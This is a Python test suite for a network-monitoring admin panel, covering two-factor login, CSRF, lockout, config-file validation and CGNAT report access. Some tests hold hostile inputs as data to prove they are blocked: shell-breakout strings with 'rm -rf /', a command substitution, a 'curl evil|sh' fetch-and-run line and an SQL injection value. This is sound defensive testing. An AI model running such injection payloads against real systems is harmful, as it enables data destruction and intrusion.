"""Painel web: login com senha + 2FA, CSRF, bloqueio, gravacao validada das configuracoes."""
from datetime import datetime, timedelta, timezone
import json
import re
import os
from pathlib import Path
import shutil
import subprocess
import tempfile
import time
import unittest
from unittest import mock

try:
    import flask  # noqa: F401
    HAVE_FLASK = True
except ImportError:
    HAVE_FLASK = False

from fmn_filters.admin import security
from fmn_filters.nfdump_compat import resolve_nfdump
from fmn_filters.admin.config_store import ConfigStore, Paths, read_env, render_env

ROOT = Path(__file__).resolve().parent.parent
TOKEN = "123456:" + "A" * 35


class FakeStore:
    def __init__(self):
        self.rows, self.fail_log, self.audits, self.ifnames, self.next_id = {}, [], [], {}, 1

    def user(self, username=None, uid=None):
        for u in self.rows.values():
            if (username is not None and u["username"] == username) or (uid is not None and u["id"] == uid):
                return dict(u)
        return None

    def users(self):
        return [dict(u) for u in sorted(self.rows.values(), key=lambda u: u["username"])]

    def create_user(self, username, pw_hash, must_change=True):
        uid = self.next_id
        self.next_id += 1
        self.rows[uid] = {"id": uid, "username": username, "pw_hash": pw_hash, "totp_secret": None, "totp_enabled": 0,
                          "totp_last_step": -1, "must_change_password": int(must_change), "disabled": 0,
                          "created_at": None, "last_login": None}

    def set_password(self, uid, pw_hash, must_change=False):
        self.rows[uid].update(pw_hash=pw_hash, must_change_password=int(must_change))

    def set_totp(self, uid, secret, enabled):
        self.rows[uid].update(totp_secret=secret, totp_enabled=int(enabled), totp_last_step=-1)

    def use_totp_step(self, uid, step):
        if self.rows[uid]["totp_last_step"] >= step:
            return False
        self.rows[uid]["totp_last_step"] = step
        return True

    def set_disabled(self, uid, disabled):
        self.rows[uid]["disabled"] = int(disabled)

    def delete_user(self, uid):
        del self.rows[uid]

    def fail(self, ip, username):
        self.fail_log.append((ip, username))

    def fails(self, ip, username, minutes=15):
        return sum(1 for i, _ in self.fail_log if i == ip), sum(1 for _, u in self.fail_log if u == username)

    def clear_fails(self, username):
        self.fail_log = [f for f in self.fail_log if f[1] != username]

    def audit(self, username, ip, action, detail=""):
        self.audits.append((username, action, detail))

    def audit_list(self, limit=200):
        return [(None, u, "ip", a, d) for u, a, d in reversed(self.audits)][:limit]

    def interfaces(self):
        return sorted(self.ifnames.items())

    def seen_interfaces(self):
        return [(334, 9e9), (999, 1e6)]

    def upsert_interface(self, idx, name):
        self.ifnames[idx] = name

    def delete_interface(self, idx):
        self.ifnames.pop(idx, None)

    def health(self):
        return {"eventos_24h": 3}

    def recent_events(self, limit=15):
        return [
            dict(time=datetime(2026, 11, 1, 10, 0),
                 rule="NAT taxa de alocacao de portas", severity="warning",
                 direction="out", ip="100.64.64.132", subscriber="100.64.64.132",
                 detection="nat", pps=1399, mbps=1.1,
                 allocs_per_min=7200, active_ports=18600),
            dict(time=datetime(2026, 11, 1, 10, 1),
                 rule="IN UDP volumetrico", severity="high", direction="in",
                 ip="45.238.170.70", subscriber="100.64.64.9",
                 pps=123456.0, mbps=812.5, detection="flow",
                 allocs_per_min=None, active_ports=None),
        ]

    def reputation_listings(self, active=True, days=7):
        if not active:
            return []
        detail = json.dumps({"suspeitos": [{"ip": "100.64.65.10", "fluxos": 42, "destinos": 300, "portas": "22"}],
                             "eventos": [], "portas_analisadas": [22]})
        return [{"entry": "45.238.170.70", "lista": "blocklist.de SSH", "categoria": "ataque/força bruta SSH",
                 "scope": "cgnat_pool", "pool": "NAT-POOL-08", "desde": datetime(2026, 11, 1), "visto": None,
                 "saiu": None, "remocao": "expira em 48 h", "detail": detail}]

    def reputation_sources(self):
        return [("blocklist_de_ssh", None, datetime(2026, 11, 1), 4911, 1, "ok", "")]

    def reputation_records(self, filters):
        from fmn_filters.admin.reputation_view import match_block
        if filters["estado"] == "historico":
            return []
        records = [dict(row, source="blocklist_de_ssh", visto=row["desde"])
                   for row in self.reputation_listings(True)]
        if filters["fonte"]:
            records = [r for r in records if r["source"] == filters["fonte"]]
        return [r for r in records if match_block(r, filters)]

    def invalidate_reputation_dnsbl_check(self):
        self.dnsbl_invalidated = True

    def threat_inbound(self, category="", ip="", days=7, limit=500):
        """No fake traffic by default; tests can add inbound sample later."""
        return []

    def threat_hits(self, category="", ip="", days=7, limit=500):
        self.threat_args = (category, ip, days)
        return [{"cpe_ip": "100.64.70.39", "remote_ip": "45.9.9.9", "protocol": "udp", "remote_port": 0,
                 "public_ip": "45.238.170.70", "scope": "cgnat_pool", "pool": "NAT-POOL-08", "category": "bot",
                 "sources": "ThreatFox (abuse.ch)", "listed_port": 3524, "malware": "Mirai",
                 "first_seen": datetime(2026, 11, 4, 8), "last_seen": datetime(2026, 11, 4, 9), "flows": 6,
                 "packets": 8192.0, "bytes": 597.0}]

    groups = None

    def asn_groups(self):
        return self.groups if self.groups is not None else [
            {"id": 1, "name": "Google / YouTube", "members": "15169 36040", "sort": 10, "builtin": 1,
             "updated_by": "", "updated_at": None}]

    def save_asn_group(self, gid, name, members, sort, user):
        self.saved_group = (gid, name, members, sort, user)
        return 1

    def delete_asn_group(self, gid):
        self.deleted_group = gid
        return 1

    def sync_asn_groups(self):
        return 2, 1, []

    def threat_summary(self, days=7):
        return [("bot", 1, 1, 1)]

    def threat_sources(self):
        return [("feodo", "Feodo Tracker (abuse.ch)", "bot", None, datetime(2026, 11, 4), 5, "ok", "")]

    saved = None

    def saved_filters(self):
        if self.saved is None:
            self.saved = [{"id": 1, "name": "Recebido: SYN", "expr": "@dst_rede and proto tcp and flags S",
                           "description": "", "category": "Recebido", "builtin": 1, "created_by": ""}]
        return list(self.saved)

    def save_filter(self, name, expr, description, user):
        self.saved_filters()
        self.saved.append({"id": len(self.saved) + 1, "name": name, "expr": expr, "description": description,
                           "category": "Meus filtros", "builtin": 0, "created_by": user})

    def delete_filter(self, fid):
        self.saved_filters()
        before = len(self.saved)
        self.saved = [x for x in self.saved if not (x["id"] == fid and not x["builtin"])]
        return before - len(self.saved)

    # Histórico e visualizações pessoais de teste: isoladas por usuário.
    views_db = None
    recent_snapshots = None

    def analysis_views(self, username):
        return [dict(v) for v in (self.views_db or {}).values() if v["username"] == username]

    def save_analysis_view(self, username, name, expr, mode, sort_by, limit,
                           period, tz, start_utc, end_utc, snapshot_json=None):
        if self.views_db is None:
            self.views_db = {}
        existing = next((v for v in self.views_db.values()
                         if v["username"] == username and v["name"] == name), None)
        idx = existing["id"] if existing else len(self.views_db)+1
        self.views_db[idx] = dict(
            id=idx, username=username, name=name, expr=expr, mode=mode,
            sort_by=sort_by, row_limit=limit, period=period, tz=tz,
            start_utc=start_utc, end_utc=end_utc, snapshot_json=snapshot_json)
        return 1

    def analysis_view_snapshot(self, username, view_id):
        v = (self.views_db or {}).get(view_id)
        return v["snapshot_json"] if v and v["username"] == username else None

    def save_recent_analysis(self, username, signature, snapshot_json):
        if self.recent_snapshots is None:
            self.recent_snapshots = {}
        self.recent_snapshots[username] = (signature, snapshot_json)
        return 1

    def recent_analysis(self, username, signature):
        pair = (self.recent_snapshots or {}).get(username)
        return pair[1] if pair and pair[0] == signature else None

    def update_analysis_view_snapshot(self, username, view_id, snapshot_json):
        v = (self.views_db or {}).get(view_id)
        if v and v["username"] == username:
            v["snapshot_json"] = snapshot_json
            return 1
        return 0

    def delete_analysis_view(self, username, view_id):
        v = (self.views_db or {}).get(view_id)
        if v and v["username"] == username:
            del self.views_db[view_id]
            return 1
        return 0

    custs = None

    def customers(self):
        if self.custs is None:
            self.custs = {}
        return [dict(c) for c in self.custs.values()]

    def save_customer(self, cid, c, user):
        self.customers()
        if not cid and any(x["name"] == c["name"] for x in self.custs.values()):
            raise Exception("(1062, Duplicate entry)")
        cid = cid or len(self.custs) + 1
        self.custs[cid] = dict(c, id=cid, updated_by=user, updated_at=None)
        return cid

    def delete_customer(self, cid):
        return 1 if self.custs.pop(cid, None) else 0

    mits = None

    def mitigations(self, limit=80):
        if self.mits is None:
            self.mits = []
        return [dict(m) for m in self.mits]

    def mitigation_status(self):
        return {"bgp": ("10.0.0.1 262687 Establ", None), "modo": ("simulate", None)}

    def mitigation_create(self, ip, prefix, status, origin, reason, duration, user):
        self.mitigations()
        self.mits.append({"id": len(self.mits) + 1, "ip": ip, "prefix": prefix, "status": status, "origin": origin,
                          "rule_name": "", "reason": reason, "peak_mbps": 0.0, "peak_pps": 0.0, "duration_min": duration,
                          "created_at": datetime(2026, 11, 1), "requested_by": user, "decided_by": user,
                          "decided_at": None, "announced_at": None, "last_seen_at": None, "expires_at": None,
                          "ended_at": None, "error": ""})
        return 1

    def mitigation_decide(self, mid, from_status, to_status, user):
        for m in self.mits or []:
            if m["id"] == mid and m["status"] == from_status:
                m.update(status=to_status, decided_by=user)
                return 1
        return 0

    health_rows = None

    def health_items(self):
        return self.health_rows

    excs = None
    synced_ids = ()

    def exceptions(self):
        if self.excs is None:
            self.excs = []
        return [dict(e) for e in self.excs]

    def save_exception(self, e, user):
        self.exceptions()
        eid = len(self.excs) + 1
        self.excs.append(dict(e, id=eid, created_by=user, expires_at=None, prefixes=0, synced_at=None, sync_error=""))
        return eid

    def delete_exception(self, eid):
        before = len(self.exceptions())
        self.excs = [e for e in self.excs if e["id"] != eid]
        return before - len(self.excs)

    def sync_exception(self, eid):
        self.synced_ids = tuple(self.synced_ids) + (eid,)
        return "AS%s: 3 prefixos" % next(e["value"] for e in self.excs if e["id"] == eid)

    def baseline_table(self):
        out = {}
        for h in range(24):
            for dt in ("wkd", "wke"):
                out[("IN UDP volumetrico", "dedicated", dt, h, "min_pps")] = (2000.0 if h < 7 else 40000.0, 5)
                out[("IN UDP volumetrico", "dedicated", dt, h, "min_mbps")] = (20.0 if h < 7 else 300.0, 5)
        return out

    def filter_rule_usual(self, rid, minute, days):
        return []

    alarm_rules = None

    def filter_rules(self):
        if self.alarm_rules is None:
            self.alarm_rules = {1: {"id": 1, "name": "SYN flood recebido", "enabled": True, "severity": "high",
                                    "direction": "in", "expr": "@dst_rede and proto tcp and flags S and not flags A",
                                    "definition": {"logic": "and", "conditions": [
                                        {"metric": "pps", "op": "gt", "value": 20000}], "consecutive": 2,
                                        "resolve_after": 5, "report": {"agg": "dstip", "top": 5}, "notify": True,
                                        "retention_days": 7},
                                    "builtin": 1, "status": "open", "last_bucket": datetime(2026, 11, 1, 12),
                                    "last_bps": 8e6, "last_pps": 30000.0, "last_flows": 900.0, "last_error": None,
                                    "incidents_7d": 1}}
        return [dict(r) for r in self.alarm_rules.values()]

    def filter_rule(self, rid):
        self.filter_rules()
        r = self.alarm_rules.get(rid)
        return dict(r) if r else None

    def save_filter_rule(self, rid, name, enabled, severity, direction, expr, definition, user):
        self.filter_rules()
        rid = rid or max(self.alarm_rules) + 1
        base = self.alarm_rules.get(rid, {"builtin": 0, "status": None, "last_bucket": None, "last_bps": 0,
                                          "last_pps": 0, "last_flows": 0, "last_error": None, "incidents_7d": 0})
        base.update(id=rid, name=name, enabled=bool(enabled), severity=severity, direction=direction, expr=expr,
                    definition=definition, updated_by=user)
        self.alarm_rules[rid] = base
        return rid

    def set_filter_rule_enabled(self, rid, enabled):
        self.alarm_rules[rid]["enabled"] = bool(enabled)

    def delete_filter_rule(self, rid):
        self.alarm_rules.pop(rid, None)

    def filter_rule_samples(self, rid, hours=6):
        return [{"t": datetime(2026, 11, 1, 12, i), "bps": 1e6 * i, "pps": 100.0 * i, "flows": 10.0 * i,
                 "bpp": 500.0, "matched": i > 3} for i in range(6)]

    def filter_incidents(self, rid=None, limit=50):
        return [{"id": 1, "rule_id": 1, "rule_name": "SYN flood recebido", "severity": "high", "status": "open",
                 "started_at": datetime(2026, 11, 1, 12, 4), "last_match_at": datetime(2026, 11, 1, 12, 5),
                 "resolved_at": None, "peak_bps": 8e6, "peak_pps": 30000.0, "peak_flows": 900.0, "matches": 2,
                 "top": [{"key": "45.238.170.70", "bps": 7e6, "pps": 20000.0, "scope": "cgnat_pool",
                          "pool": "NAT-POOL-08", "assinantes": ["100.64.65.10"]}]}]

    synced = None

    def sync_prefixes(self, cfg, profile):
        from fmn_filters.net_prefixes import rows
        self.synced = rows(cfg, profile)
        return len(self.synced)

    def with_connection(self, fn):
        class Cur:
            def execute(self, sql, params=()):
                self.sql = sql

            def fetchall(self):
                return []

            def fetchone(self):
                return (None,)

        class Conn:
            def cursor(self):
                return Cur()
        return fn(Conn())


def make_tree(tmp: Path):
    """Arquivos como no servidor: links em /etc/orbymon apontando para managed/."""
    etc, managed, calib = tmp / "etc", tmp / "etc" / "managed", tmp / "calibration"
    managed.mkdir(parents=True)
    calib.mkdir()
    profile = json.loads((ROOT / "rules" / "cgnat-profiles.a10.json").read_text())
    (managed / "cgnat-profiles.json").write_text(json.dumps(profile))
    cfg = json.loads((ROOT / "rules" / "bidir.example.json").read_text())
    cfg["cgnat_profile_path"] = str(etc / "cgnat-profiles.json")
    (managed / "bidir.json").write_text(json.dumps(cfg))
    (managed / "telegram.env").write_text("TELEGRAM_BOT_TOKEN=%s\nTELEGRAM_CHAT_IDS=-1001\n" % TOKEN)
    (managed / "retention.env").write_text("ORBYMON_LOG_RETENTION_DAYS=15\nORBYMON_FLOW_RETENTION_DAYS=15\n")
    (managed / "reputation.env").write_text("ORBYMON_REP_DISABLED=''\nABUSEIPDB_API_KEY=''\n")
    (etc / "reputation.env").symlink_to(managed / "reputation.env")
    (tmp / "nat").mkdir()
    fixture = ROOT / "tests" / "fixtures" / "nfcapd.20261101120000"
    (tmp / "flows" / "huawei").mkdir(parents=True)
    import shutil as _sh, time as _t
    _sh.copy(fixture, tmp / "flows" / "huawei" / fixture.name)
    os.utime(tmp / "flows" / "huawei" / fixture.name, (_t.time() - 60, _t.time() - 60))
    for name in ("bidir.json", "cgnat-profiles.json", "telegram.env", "retention.env"):
        (etc / name).symlink_to(managed / name)
        os.chmod(managed / name, 0o640)
    return {"ORBYMON_ADMIN_TESTING": "1", "ORBYMON_CONFIG": str(etc / "bidir.json"),
            "ORBYMON_TELEGRAM_ENV": str(etc / "telegram.env"), "ORBYMON_RETENTION_ENV": str(etc / "retention.env"),
            "ORBYMON_CALIBRATION_DIR": str(calib), "ORBYMON_ADMIN_BACKUP_DIR": str(tmp / "backups"),
            "ORBYMON_REPUTATION_ENV": str(etc / "reputation.env"), "ORBYMON_THREAT_ENV": str(etc / "threat.env"), "ORBYMON_RADIUS_ENV": str(etc / "radius.env"), "ORBYMON_BACKUP_DIR": str(tmp / "backups"), "ORBYMON_NOTIFY_ENV": str(etc / "notify.env"), "ORBYMON_MITIGATION_CONFIG": str(etc / "mitigation.json"), "ORBYMON_NAT_DIR": str(tmp / "nat"),
            "ORBYMON_FLOW_ROOT": str(tmp / "flows"), "ORBYMON_QUERY_LOCK": str(tmp / "query.lock")}


class EnvFileTests(unittest.TestCase):
    def test_render_and_read_roundtrip(self):
        text = render_env({"A": "x y", "B": 5, "C": ""}, "teste")
        with tempfile.TemporaryDirectory() as d:
            p = Path(d) / "f.env"
            p.write_text(text)
            self.assertEqual(read_env(p), {"A": "x y", "B": "5", "C": ""})

    def test_render_rejects_shell_breakout(self):
        for bad in ("a'; rm -rf /; '", "a\nB=1", "a\\"):
            with self.assertRaises(ValueError):
                render_env({"A": bad}, "teste")
        with self.assertRaises(ValueError):
            render_env({"lower": "x"}, "teste")

    def test_read_env_never_executes(self):
        with tempfile.TemporaryDirectory() as d:
            p, marker = Path(d) / "f.env", Path(d) / "pwned"
            p.write_text("X=$(touch %s)\n" % marker)
            self.assertEqual(read_env(p)["X"], "$(touch %s)" % marker)
            self.assertFalse(marker.exists())

    def test_notify_reads_env_file(self):
        from fmn_filters import notify_telegram
        with tempfile.TemporaryDirectory() as d:
            p = Path(d) / "t.env"
            p.write_text(render_env({"TELEGRAM_BOT_TOKEN": TOKEN, "TELEGRAM_CHAT_IDS": "-100"}, "t"))
            sent = []

            class Fake:
                def __init__(self, token, chats):
                    sent.append((token, chats))

                def send(self, text):
                    sent.append(text)
            with mock.patch.object(notify_telegram, "Telegram", Fake):
                self.assertEqual(notify_telegram.main(["--env-file", str(p), "--test"]), 0)
            self.assertEqual(sent[0], (TOKEN, ["-100"]))


class ConfigStoreTests(unittest.TestCase):
    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp())
        self.env = make_tree(self.tmp)
        self.store = ConfigStore(Paths(self.env))

    def tearDown(self):
        shutil.rmtree(self.tmp)

    def test_write_follows_symlink_keeps_mode_and_backs_up(self):
        cfg = self.store.bidir()
        cfg["cooldown_minutes"] = 33
        self.store.save_bidir(cfg)
        link = Path(self.env["ORBYMON_CONFIG"])
        self.assertTrue(link.is_symlink())
        self.assertEqual(json.loads(link.read_text())["cooldown_minutes"], 33)
        self.assertEqual(os.stat(link).st_mode & 0o777, 0o640)
        self.assertEqual(len(list((self.tmp / "backups").glob("bidir.json.*"))), 1)

    def test_invalid_network_changes_nothing(self):
        cfg, prof = self.store.bidir(), self.store.profile()
        before = Path(self.env["ORBYMON_CONFIG"]).read_text()
        prof["cgnat_pools"].append("8.8.8.0/26")            # fora dos blocos protegidos
        with self.assertRaises(ValueError):
            self.store.save_network(cfg, prof)
        self.assertEqual(Path(self.env["ORBYMON_CONFIG"]).read_text(), before)

    def test_retention_never_writes_archive_command(self):
        Path(self.env["ORBYMON_RETENTION_ENV"]).write_text("ORBYMON_ARCHIVE_CMD=curl evil|sh\n")
        self.store.save_retention(7, 9)
        text = Path(self.env["ORBYMON_RETENTION_ENV"]).read_text()
        self.assertNotIn("ARCHIVE", text)
        self.assertEqual(read_env(Path(self.env["ORBYMON_RETENTION_ENV"]))["ORBYMON_LOG_RETENTION_DAYS"], "7")

    def test_apply_calibration_only_limits(self):
        cfg = self.store.bidir()
        proposal = json.loads(json.dumps(cfg))
        proposal["rules"][0]["limits"]["dedicated"]["min_pps"] = 77777
        proposal["rules"][0]["severity"] = "critical"          # nao deve ser aplicado
        proposal["cooldown_minutes"] = 1
        (Path(self.env["ORBYMON_CALIBRATION_DIR"]) / "bidir.proposed.json").write_text(json.dumps(proposal))
        changed = self.store.apply_calibration()
        new = self.store.bidir()
        self.assertEqual(new["rules"][0]["limits"]["dedicated"]["min_pps"], 77777)
        self.assertEqual(new["rules"][0]["severity"], cfg["rules"][0]["severity"])
        self.assertEqual(new["cooldown_minutes"], cfg["cooldown_minutes"])
        self.assertEqual(len(changed), 1)


@unittest.skipUnless(HAVE_FLASK, "flask nao instalado")
class PanelTests(unittest.TestCase):
    def setUp(self):
        from fmn_filters.admin.app import create_app
        self.tmp = Path(tempfile.mkdtemp())
        self.env = make_tree(self.tmp)
        self.db = FakeStore()
        self.db.create_user("admin", security.hash_password("senha-forte-123"), must_change=False)
        self.sent = []
        sent = self.sent

        class FakeTelegram:
            def __init__(self, token, chats):
                self.token = token

            def send(self, text):
                sent.append(text)

            def call(self, method, payload=None):
                return [{"message": {"chat": {"id": -1009, "title": "NOC"}}}]
        self.app = create_app(self.db, ConfigStore(Paths(self.env)), env=self.env, telegram_factory=FakeTelegram)
        self.c = self.app.test_client()

    def tearDown(self):
        shutil.rmtree(self.tmp)

    def csrf(self):
        self.c.get("/login")
        with self.c.session_transaction() as s:
            return s["csrf"]

    def post(self, url, **data):
        data["csrf"] = self.csrf()
        return self.c.post(url, data=data)

    def login(self, user="admin", password="senha-forte-123", now=None):
        r = self.post("/login", username=user, password=password)
        self.assertEqual(r.status_code, 302, r.data)
        u = self.db.user(username=user)
        if not u["totp_enabled"]:
            self.assertIn("/login/enroll", r.headers["Location"])
            page = self.c.get("/login/enroll")
            self.assertIn(b"data:image/svg+xml", page.data)
            with self.c.session_transaction() as s:
                secret = s["enroll_secret"]
            r = self.post("/login/enroll", code=security.totp_now(secret, now))
        else:
            r = self.post("/login/2fa", code=security.totp_now(u["totp_secret"], now))
        self.assertEqual(r.status_code, 302, r.data)
        self.assertTrue(r.headers["Location"].endswith("/"))
        return self.db.user(username=user)

    # ----- autenticacao
    def test_requires_login_and_sets_security_headers(self):
        r = self.c.get("/rede")
        self.assertEqual(r.status_code, 302)
        self.assertIn("/login", r.headers["Location"])
        r = self.c.get("/login")
        self.assertIn("script-src 'none'", r.headers["Content-Security-Policy"])
        self.assertEqual(r.headers["X-Frame-Options"], "DENY")

    def test_post_without_csrf_rejected(self):
        self.c.get("/login")
        r = self.c.post("/login", data={"username": "admin", "password": "senha-forte-123"})
        self.assertEqual(r.status_code, 400)

    def test_password_alone_is_not_enough(self):
        self.login()
        self.post("/logout")
        r = self.post("/login", username="admin", password="senha-forte-123")
        self.assertIn("/login/2fa", r.headers["Location"])
        self.assertEqual(self.c.get("/rede").status_code, 302)          # ainda sem acesso
        r = self.post("/login/2fa", code="000000")
        self.assertEqual(r.status_code, 401)

    def test_totp_code_cannot_be_reused(self):
        now = time.time()
        user = self.login(now=now)          # o codigo do passo atual foi usado na ativacao
        self.post("/logout")
        self.post("/login", username="admin", password="senha-forte-123")
        r = self.post("/login/2fa", code=security.totp_now(user["totp_secret"], now))
        self.assertEqual(r.status_code, 401)

    def test_lockout_after_failures(self):
        for _ in range(5):
            self.assertEqual(self.post("/login", username="admin", password="errada-errada").status_code, 401)
        r = self.post("/login", username="admin", password="senha-forte-123")
        self.assertEqual(r.status_code, 429)

    def test_unknown_user_same_answer(self):
        r = self.post("/login", username="naoexiste", password="qualquer-coisa")
        self.assertEqual(r.status_code, 401)
        self.assertIn("Usuário ou senha incorretos".encode(), r.data)

    def test_idle_timeout(self):
        self.login()
        with self.c.session_transaction() as s:
            s["seen"] = time.time() - 3600
        r = self.c.get("/")
        self.assertIn("/login", r.headers["Location"])

    def test_disabled_user_kicked_out(self):
        user = self.login()
        self.db.set_disabled(user["id"], True)
        self.assertEqual(self.c.get("/").status_code, 302)

    def test_must_change_password(self):
        self.db.create_user("novo", security.hash_password("provisoria-123"), must_change=True)
        self.login("novo", "provisoria-123")
        r = self.c.get("/rede")
        self.assertIn("/senha", r.headers["Location"])
        r = self.post("/senha", current="provisoria-123", new="nova-senha-segura", confirm="nova-senha-segura")
        self.assertEqual(r.status_code, 302)
        self.assertEqual(self.c.get("/rede").status_code, 200)

    def test_status_shows_nat_port_metrics_not_nat_pps_or_mbps(self):
        self.login()
        page = self.c.get("/")
        self.assertEqual(page.status_code, 200)
        text = page.data.decode("utf-8")
        self.assertIn("7.200 alocações/min", text)
        self.assertIn("18.600 portas ativas", text)
        self.assertIn("123.456 pps", text)
        self.assertIn("812.5 Mbps", text)
        self.assertNotIn("1.399 pps", text)
        self.assertNotIn("1.1 Mbps", text)
        self.assertIn("Indicadores do evento", text)

    def test_nat_requires_explicit_allowlist_and_csrf(self):
        self.assertEqual(self.c.get("/cgnat-mikrotik").status_code,302)
        user=self.login()
        self.assertEqual(self.c.get("/cgnat-mikrotik").status_code,403)
        self.env["ORBYMON_NAT_ALLOWED_UIDS"]=str(user["id"])
        self.assertEqual(self.c.get("/cgnat-mikrotik").status_code,200)
        self.assertEqual(self.c.post("/cgnat-mikrotik",data={}).status_code,400)
        with mock.patch("fmn_filters.admin.nat_view.client"), mock.patch("fmn_filters.admin.nat_view.search",return_value=dict(rows=[],limited=False,private_ips_in_returned_sample=[])):
            r=self.post("/cgnat-mikrotik",mode="public",ip="201.130.30.172")
            self.assertEqual(r.status_code,200)
            self.assertTrue(any(a[1]=="cgnat_consulta" for a in self.db.audits))
            self.assertTrue(any(a[1]=="cgnat_resultado" for a in self.db.audits))
            self.assertFalse(any("201.130.30.172" in a[2] for a in self.db.audits))
        self.post("/usuarios",action="reset2fa",uid=str(user["id"]))
        self.assertTrue(self.db.user(uid=user["id"])["totp_enabled"])

    def test_cgnat_outbound_requires_allowlist(self):
        self.assertEqual(self.c.get("/cgnat-saida").status_code,302)
        self.assertEqual(self.c.get("/cgnat-pesquisa").status_code,302)
        user=self.login()
        self.assertEqual(self.c.get("/cgnat-saida").status_code,403)
        self.assertEqual(self.c.get("/cgnat-pesquisa").status_code,403)
        self.env["ORBYMON_NAT_ALLOWED_UIDS"]=str(user["id"])
        with mock.patch("fmn_filters.cgnat_outbound.load",return_value={"zone":"America/Bahia"}):
            with mock.patch.object(self.db,"_q",return_value=[],create=True):
                r=self.c.get("/cgnat-saida")
                self.assertEqual(r.status_code,200)
                self.assertIn(b"CGNAT",r.data)

    def test_analysis_report_public_port_stays_in_existing_page(self):
        path = "/analise"
        # O próprio painel já exige autenticação/2FA.
        self.assertEqual(self.c.get(path).status_code, 302)
        self.login()
        # Relatório público aparece sem a allowlist de CGNAT privado.
        self.assertIn(b"report_ip", self.c.get(path).data)
        # As rotas de NAT privado permanecem restritas.
        self.assertEqual(self.c.get("/cgnat-portas-investigar").status_code, 403)
        from fmn_filters import partner_cgnat_evidence as pe
        with mock.patch.object(pe, "report") as report:
            prefill = self.c.get(path + "?report_ip=45.238.171.3&report_direction=out&report_protocol=tcp"
                                 "&report_remote_port=23&report_remote_ip=8.8.8.8"
                                 "&report_start=2026-12-21T16:30&report_end=2026-12-21T16:40")
            self.assertIn(b'name="report_remote_port" value="23"', prefill.data)
            self.assertIn(b'name="report_remote_ip" value="8.8.8.8"', prefill.data)
            self.assertIn(b'name="report_start" value="2026-12-21T16:30"', prefill.data)
            self.assertEqual(prefill.status_code, 200)
            self.assertIn(b"45.238.171.3", prefill.data)
            self.assertIn(b"report_ip", prefill.data)
            report.assert_not_called()
            end = datetime.now(timezone.utc).replace(second=0,microsecond=0) - timedelta(minutes=3)
            start = end - timedelta(minutes=10)
            args = dict(report_ip="45.238.171.3", report_protocol="tcp",
                        report_direction="out", report_mode="flows",
                        report_start=start.strftime("%Y-%m-%dT%H:%M"),
                        report_end=end.strftime("%Y-%m-%dT%H:%M"),
                        report_public_port="")
            wrong = self.post(path, action="public_report",
                              **{**args, "report_ip":"45.238.171.3;rm"})
            self.assertEqual(wrong.status_code, 200)
            self.assertIn("informe um endereço IPv4 público válido".encode(), wrong.data)
            report.assert_not_called()
            opts = pe.parse({k.removeprefix("report_"):v for k,v in args.items()},now=end+timedelta(minutes=3))
            report.return_value = dict(
                query=opts, files=2, expr=pe.expression(opts),
                note="Evidência NetStream amostrada; relatório não exaustivo.", limited=True,
                rows=[{
                    "Protocolo":"TCP", "IP público":"45.238.171.3",
                    "Porta pública":22345, "IP remoto":"8.8.8.8",
                    "Porta remota":"443", "Início UTC":"2026-12-21 16:34",
                    "Fim UTC":"2026-12-21 16:35", "Flags TCP (fluxo)":"SA",
                    "Pacotes estimados":200, "Bytes estimados":50000,
                    "Interface entrada":"16", "Interface saída":"334",
                }],
                columns=pe.COLUMNS,
            )
            page = self.post(path, action="public_report", **args)
            self.assertEqual(page.status_code,200,page.data[:350])
            self.assertIn(b"22345",page.data)
            self.assertIn(b"0,050 MB / 200 pacotes",page.data)
            self.assertIn("Data/hora UTC".encode(),page.data)
            self.assertEqual(report.call_count,1)
            csv = self.post(path, action="public_report_csv", **args)
            self.assertEqual(csv.status_code,200,csv.data[:300])
            self.assertIn(b"text/csv",csv.content_type.encode())
            self.assertIn(b"22345",csv.data)
            self.assertIn(b"attachment",csv.headers["Content-Disposition"].encode())
            self.assertEqual(len(csv.data.decode("utf-8-sig").splitlines()[0].split(";")),4)
            detailed = self.post(path, action="public_report_detail_csv", **args)
            self.assertEqual(detailed.status_code, 200)
            self.assertIn(b"Porta remota", detailed.data)
            self.assertIn("Início UTC".encode(), detailed.data)
            self.assertIn(b"orbyflow-evidencias-tcp-out.csv", detailed.headers["Content-Disposition"].encode())
            self.assertTrue(all("45.238.171.3" not in a[2] for a in self.db.audits))
        self.assertNotIn("partner_cgnat_page",self.app.view_functions)
        self.assertEqual(self.c.get("/parceiro-cgnat-portas").status_code,404)

    def test_port_destination_investigation_requires_nat_permission_and_valid_ip(self):
        path = "/cgnat-portas-investigar"
        self.assertEqual(self.c.get(path).status_code, 302)
        user = self.login()
        self.assertEqual(self.c.get(path).status_code, 403)
        self.env["ORBYMON_NAT_ALLOWED_UIDS"] = str(user["id"])
        self.assertEqual(self.c.get(path).status_code, 200)
        with mock.patch.object(self.db, "_q", return_value=[], create=True) as query:
            bad = self.post(path, ip="100.80.6.113' OR 1=1")
            self.assertEqual(bad.status_code, 200)
            self.assertIn("Informe um endereço IPv4 válido".encode(), bad.data)
            self.assertEqual(query.call_count, 0)
            good = self.post(path, ip="100.80.6.113")
            self.assertEqual(good.status_code, 200)
            self.assertEqual(query.call_count, 2)
            self.assertTrue(all("100.80.6.113" not in audit[2]
                                for audit in self.db.audits))
            self.assertIn(b"Somente leitura".lower(), good.data.lower())

    def test_cgnat_baseline_is_nat_restricted_read_only_and_preliminary(self):
        path = "/cgnat-linha-base"
        self.assertEqual(self.c.get(path).status_code, 302)
        user = self.login()
        self.assertEqual(self.c.get(path).status_code, 403)
        self.env["ORBYMON_NAT_ALLOWED_UIDS"] = str(user["id"])
        start = datetime(2026, 12, 18, 15, 40)
        end = datetime(2026, 12, 18, 16, 30)
        origins = [("100.80.3.80", "201.130.30.208", "tcp", 1008,
                    11, 5, 10, 0.50, 0.99, 0, end)]
        peers = [("100.80.3.80", "107.151.196.33", 701, "tcp",
                  11, 3, 176, end)]
        with mock.patch.object(self.db, "_q",
                               side_effect=[(11, start, end, 12), origins, peers],
                               create=True) as query:
            resp = self.c.get(path)
        self.assertEqual(resp.status_code, 200, resp.data)
        self.assertIn("amostra ainda insuficiente".encode(), resp.data.lower())
        self.assertIn(b"107.151.196.33", resp.data)
        self.assertEqual(query.call_count, 3)
        sql = [call.args[0] for call in query.call_args_list]
        self.assertTrue(all("SELECT " in text for text in sql))
        self.assertIn("FROM orby_cgnat_port_activity_view", sql[1])
        self.assertIn("FROM orbymon_private.orby_cgnat_port_destinations", sql[2])
        self.assertTrue(any(a[1] == "cgnat_linha_base_consulta"
                            for a in self.db.audits))

    def test_cgnat_baseline_readiness_does_not_imply_security(self):
        path = "/cgnat-linha-base"
